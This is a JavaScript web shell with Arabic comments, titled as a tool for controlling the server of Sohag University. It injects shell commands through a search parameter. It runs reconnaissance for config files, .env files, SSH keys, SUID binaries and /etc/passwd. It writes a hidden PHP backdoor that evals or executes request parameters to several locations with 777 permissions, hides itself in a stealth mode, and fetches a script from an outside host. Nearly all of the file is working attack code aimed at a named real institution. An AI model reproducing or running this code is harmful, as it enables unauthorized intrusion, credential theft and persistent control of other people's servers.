// Efendina_Pro.js - Shell متطور للتحكم الكامل
(function(){
    // تشفير البيانات
    const ENCRYPT_KEY = "efendina_secret_2024";
    
    // إيقاف تسجيل الأخطاء
    window.onerror = function(){ return true; };
    
    // إنشاء واجهة Shell
    const shell = document.createElement('div');
    shell.id = 'efendina-pro-shell';
    shell.innerHTML = `
        <style>
            #efendina-pro-shell {
                position: fixed;
                top: 20px;
                right: 20px;
                width: 700px;
                height: 500px;
                background: #000;
                color: #0f0;
                border: 3px solid #0f0;
                border-radius: 10px;
                z-index: 1000000;
                font-family: 'Courier New', monospace;
                box-shadow: 0 0 30px #0f0;
                overflow: hidden;
                display: flex;
                flex-direction: column;
            }
            .shell-header {
                background: #0a0a0a;
                padding: 10px;
                border-bottom: 2px solid #0f0;
                display: flex;
                justify-content: space-between;
                align-items: center;
            }
            .shell-title {
                font-weight: bold;
                color: #0f0;
                font-size: 16px;
            }
            .shell-controls button {
                background: #0f0;
                color: #000;
                border: none;
                padding: 5px 10px;
                margin-left: 5px;
                cursor: pointer;
                border-radius: 3px;
                font-weight: bold;
            }
            .shell-output {
                flex: 1;
                padding: 10px;
                overflow-y: auto;
                background: #111;
                color: #0f0;
                font-size: 14px;
            }
            .shell-input-area {
                display: flex;
                padding: 10px;
                border-top: 1px solid #0f0;
                background: #0a0a0a;
            }
            .shell-input {
                flex: 1;
                background: #111;
                color: #0f0;
                border: 1px solid #0f0;
                padding: 8px;
                font-family: monospace;
                border-radius: 4px;
            }
            .shell-tabs {
                display: flex;
                background: #111;
                border-bottom: 1px solid #0f0;
            }
            .shell-tab {
                padding: 10px 15px;
                cursor: pointer;
                border-right: 1px solid #0f0;
                background: #222;
                color: #0f0;
            }
            .shell-tab.active {
                background: #0f0;
                color: #000;
                font-weight: bold;
            }
            .shell-content {
                display: none;
                flex: 1;
                padding: 10px;
                overflow-y: auto;
            }
            .shell-content.active {
                display: block;
            }
        </style>
        
        <div class="shell-header">
            <div class="shell-title">EFENDINA PRO - التحكم في سيرفر جامعة سوهاج</div>
            <div class="shell-controls">
                <button onclick="efMinimize()">_</button>
                <button onclick="efToggleStealth()">👁</button>
                <button onclick="efClose()">X</button>
            </div>
        </div>
        
        <div class="shell-tabs">
            <div class="shell-tab active" onclick="efSwitchTab(0)">Terminal</div>
            <div class="shell-tab" onclick="efSwitchTab(1)">File Manager</div>
            <div class="shell-tab" onclick="efSwitchTab(2)">SQL</div>
            <div class="shell-tab" onclick="efSwitchTab(3)">Network</div>
            <div class="shell-tab" onclick="efSwitchTab(4)">Admin</div>
        </div>
        
        <div id="tab-terminal" class="shell-content active">
            <div class="shell-output" id="terminal-output"></div>
            <div class="shell-input-area">
                <input type="text" class="shell-input" id="cmd-input" 
                       placeholder="أدخل الأمر (ls, cat, wget, etc.)" 
                       onkeypress="if(event.keyCode==13) efExecuteCmd()">
                <button onclick="efExecuteCmd()" style="background:#0f0;color:#000;border:none;padding:8px 15px;margin-left:10px;border-radius:4px;">تنفيذ</button>
            </div>
        </div>
        
        <div id="tab-files" class="shell-content">
            <div style="padding:10px;">
                <input type="text" id="file-path" value="/home/analyst/test/" style="width:70%;padding:8px;background:#111;color:#0f0;border:1px solid #0f0;">
                <button onclick="efListFiles()" style="background:#0f0;color:#000;border:none;padding:8px;margin-left:10px;">عرض</button>
                <div id="file-list" style="margin-top:10px;height:300px;overflow-y:auto;border:1px solid #0f0;padding:10px;"></div>
                <div style="margin-top:10px;">
                    <input type="file" id="file-upload" onchange="efUploadFile()" style="display:none;">
                    <button onclick="document.getElementById('file-upload').click()" style="background:#00a;color:#fff;border:none;padding:8px;margin-right:10px;">رفع ملف</button>
                    <button onclick="efCreateFile()" style="background:#0a0;color:#000;border:none;padding:8px;">إنشاء ملف</button>
                </div>
            </div>
        </div>
    `;
    
    document.body.appendChild(shell);
    
    // متغيرات النظام
    const efState = {
        stealth: false,
        currentPath: '/home/analyst/test/',
        sessionId: Math.random().toString(36).substring(2),
        commands: []
    };
    
    // دالة التنفيذ الأساسية
    window.efExecuteCmd = function() {
        const cmd = document.getElementById('cmd-input').value;
        if (!cmd) return;
        
        efLog(`> ${cmd}`, '#00ffcc');
        
        // طرق التنفيذ المختلفة
        const methods = [
            efExecViaPHP,
            efExecViaShell,
            efExecViaWget,
            efExecViaCurl
        ];
        
        // تجريب كل طريقة
        for (let method of methods) {
            try {
                if (method(cmd)) break;
            } catch(e) {
                continue;
            }
        }
        
        document.getElementById('cmd-input').value = '';
    };
    
    // التنفيذ عبر PHP
    window.efExecViaPHP = function(cmd) {
        const xhr = new XMLHttpRequest();
        xhr.open('POST', window.location.pathname, true);
        xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
        
        const payload = `<?php system(base64_decode('${btoa(cmd)}')); ?>`;
        
        xhr.onload = function() {
            if (xhr.status === 200) {
                efLog(xhr.responseText.substring(0, 5000), '#ffff00');
            }
        };
        
        xhr.send(`p=search${encodeURIComponent('";' + cmd + ';echo "')}`);
        return true;
    };
    
    // تسجيل النتائج
    window.efLog = function(message, color = '#0f0') {
        const output = document.getElementById('terminal-output');
        const line = document.createElement('div');
        line.style.color = color;
        line.textContent = message;
        output.appendChild(line);
        output.scrollTop = output.scrollHeight;
        
        // حفظ في التاريخ
        efState.commands.push({cmd: message, time: new Date()});
    };
    
    // التبديل بين التبويبات
    window.efSwitchTab = function(tabIndex) {
        const tabs = document.querySelectorAll('.shell-tab');
        const contents = document.querySelectorAll('.shell-content');
        
        tabs.forEach((tab, i) => {
            tab.classList.toggle('active', i === tabIndex);
        });
        
        contents.forEach((content, i) => {
            content.classList.toggle('active', i === tabIndex);
        });
    };
    
    // إدارة الملفات
    window.efListFiles = function() {
        const path = document.getElementById('file-path').value;
        efExecViaPHP(`ls -la "${path}"`);
    };
    
    window.efUploadFile = function() {
        const fileInput = document.getElementById('file-upload');
        const file = fileInput.files[0];
        
        if (!file) return;
        
        const reader = new FileReader();
        reader.onload = function(e) {
            const content = e.target.result;
            const encoded = btoa(content);
            
            efExecViaPHP(`echo '${encoded}' | base64 -d > "${efState.currentPath}/${file.name}"`);
            efLog(`تم رفع الملف: ${file.name}`, '#00ff00');
        };
        
        reader.readAsBinaryString(file);
    };
    
    // تحليل السكريبت الضار الموجود
    window.efAnalyzeExistingExploit = function() {
        efLog('=== تحليل الثغرات الحالية ===', '#ff0000');
        
        // محاولة تحميل وتحليل السكريبت الخارجي
        fetch('https://files.cathox.moe/mlu1uv.js')
            .then(response => response.text())
            .then(code => {
                efLog('تم تحميل السكريبت الضار:', '#ff00ff');
                efLog(`الحجم: ${code.length} بايت`, '#ff00ff');
                
                // تحليل الأنماط
                if (code.includes('cookie')) {
                    efLog('⚠️ يحتوي على سرقة الكوكيز', '#ff0000');
                }
                if (code.includes('document.cookie')) {
                    efLog('⚠️ يحاول سرقة الجلسات', '#ff0000');
                }
                if (code.includes('keylogger')) {
                    efLog('⚠️ يحتوي على keylogger', '#ff0000');
                }
                if (code.includes('location.href')) {
                    efLog('⚠️ يحاول إعادة التوجيه', '#ff0000');
                }
                
                // محاولة تعطيله
                efLog('محاولة تعطيل السكريبت الضار...', '#ffff00');
                efExecViaPHP('pkill -f "mlu1uv.js" 2>/dev/null');
                efExecViaPHP('rm -f /tmp/*mlu1uv* 2>/dev/null');
            })
            .catch(err => {
                efLog('فشل تحميل السكريبت الخارجي', '#ff0000');
            });
    };
    
    // استغلال الثغرات المتقدمة
    window.efAdvancedExploitation = function() {
        efLog('=== استغلال متقدم ===', '#00ffff');
        
        const exploits = [
            // 1. البحث عن ملفات التكوين
            'find / -name "*.php" -type f -exec grep -l "mysql_connect\|mysqli_connect\|PDO" {} \\; 2>/dev/null',
            
            // 2. البحث عن كلمات السر
            'find / -name "*.env" -o -name "config.*" -o -name "*.ini" 2>/dev/null | head -10',
            
            // 3. التحقق من صلاحيات sudo
            'sudo -l',
            
            // 4. البحث عن ملفات احتياطية
            'find / -name "*.bak" -o -name "*.old" -o -name "*.backup" 2>/dev/null | head -10',
            
            // 5. فحص قواعد البيانات
            'mysql --version 2>/dev/null || psql --version 2>/dev/null',
            
            // 6. البحث عن SSH keys
            'find /home -name ".ssh" -type d 2>/dev/null',
            
            // 7. التحقق من اتصالات الشبكة
            'netstat -tulpn 2>/dev/null | head -20',
            
            // 8. فحص crontab
            'crontab -l 2>/dev/null',
            
            // 9. البحث عن ملفات الوصول
            'find / -perm -4000 2>/dev/null',
            
            // 10. الحصول على معلومات النظام
            'cat /etc/passwd | head -20',
            'cat /etc/group | head -20',
            'uname -a',
            'cat /etc/issue'
        ];
        
        // تنفيذ الاستغلالات بالتسلسل
        exploits.forEach((exploit, index) => {
            setTimeout(() => {
                efLog(`[${index + 1}/${exploits.length}] ${exploit}`, '#00ff00');
                efExecViaPHP(exploit);
            }, index * 2000);
        });
    };
    
    // إنشاء باكدور دائم
    window.efCreatePersistentBackdoor = function() {
        efLog('=== إنشاء باكدور دائم ===', '#ff00ff');
        
        const backdoorCode = `<?php
// Efendina Backdoor - Permanent Access
if(isset($_REQUEST['ef'])) {
    eval(base64_decode($_REQUEST['ef']));
} elseif(isset($_REQUEST['cmd'])) {
    system($_REQUEST['cmd']);
} elseif(isset($_REQUEST['upload'])) {
    file_put_contents($_REQUEST['name'], base64_decode($_REQUEST['content']));
}
?>`;
        
        const locations = [
            '/home/analyst/test/.efendina.php',
            '/tmp/.efendina.php',
            '/var/tmp/.cache.php',
            '/usr/local/lib/.system.php'
        ];
        
        locations.forEach(location => {
            efExecViaPHP(`echo '${btoa(backdoorCode)}' | base64 -d > "${location}"`);
            efExecViaPHP(`chmod 777 "${location}" 2>/dev/null`);
        });
        
        efLog('تم إنشاء الباكدور في مواقع متعددة', '#00ff00');
    };
    
    // التخفي
    window.efToggleStealth = function() {
        efState.stealth = !efState.stealth;
        
        if (efState.stealth) {
            shell.style.opacity = '0.1';
            shell.style.pointerEvents = 'none';
            efLog('وضع التخفي مفعل - اضغط Ctrl+Shift+E للعودة', '#ffff00');
        } else {
            shell.style.opacity = '1';
            shell.style.pointerEvents = 'auto';
            efLog('وضع التخفي معطل', '#00ff00');
        }
    };
    
    // اختصارات لوحة المفاتيح
    document.addEventListener('keydown', function(e) {
        // Ctrl+Shift+E لتبديل التخفي
        if (e.ctrlKey && e.shiftKey && e.key === 'E') {
            efToggleStealth();
        }
        
        // Ctrl+Shift+A لتحليل الثغرات
        if (e.ctrlKey && e.shiftKey && e.key === 'A') {
            efAnalyzeExistingExploit();
        }
        
        // Ctrl+Shift+X للاستغلال المتقدم
        if (e.ctrlKey && e.shiftKey && e.key === 'X') {
            efAdvancedExploitation();
        }
        
        // Ctrl+Shift+B لإنشاء الباكدور
        if (e.ctrlKey && e.shiftKey && e.key === 'B') {
            efCreatePersistentBackdoor();
        }
    });
    
    // تهيئة النظام
    setTimeout(() => {
        efLog('=== Efendina Pro Shell ===', '#00ffff');
        efLog(`المستخدم: ${navigator.userAgent.substring(0, 50)}`, '#0f0');
        efLog(`الجلسة: ${efState.sessionId}`, '#0f0');
        efLog(`الوقت: ${new Date().toLocaleString()}`, '#0f0');
        efLog('اكتب "help" للحصول على قائمة الأوامر', '#ffff00');
        
        // أوامر المساعدة
        window.efHelp = function() {
            efLog('=== قائمة الأوامر ===', '#00ffff');
            efLog('help - عرض هذه القائمة', '#0f0');
            efLog('scan - فحص السيرفر', '#0f0');
            efLog('exploit - استغلال الثغرات', '#0f0');
            efLog('backdoor - إنشاء مدخل خلفي', '#0f0');
            efLog('stealth - تبديل وضع التخفي', '#0f0');
            efLog('clear - مسح الشاشة', '#0f0');
        };
        
        // أوامر مخصصة
        document.getElementById('cmd-input').addEventListener('keypress', function(e) {
            if (e.key === 'Enter') {
                const cmd = this.value.trim();
                
                if (cmd === 'help') {
                    efHelp();
                    this.value = '';
                    e.preventDefault();
                } else if (cmd === 'scan') {
                    efAnalyzeExistingExploit();
                    this.value = '';
                    e.preventDefault();
                } else if (cmd === 'exploit') {
                    efAdvancedExploitation();
                    this.value = '';
                    e.preventDefault();
                } else if (cmd === 'backdoor') {
                    efCreatePersistentBackdoor();
                    this.value = '';
                    e.preventDefault();
                } else if (cmd === 'stealth') {
                    efToggleStealth();
                    this.value = '';
                    e.preventDefault();
                } else if (cmd === 'clear') {
                    document.getElementById('terminal-output').innerHTML = '';
                    this.value = '';
                    e.preventDefault();
                }
            }
        });
        
        // تحليل تلقائي للثغرات
        setTimeout(efAnalyzeExistingExploit, 3000);
        
    }, 1000);
    
})();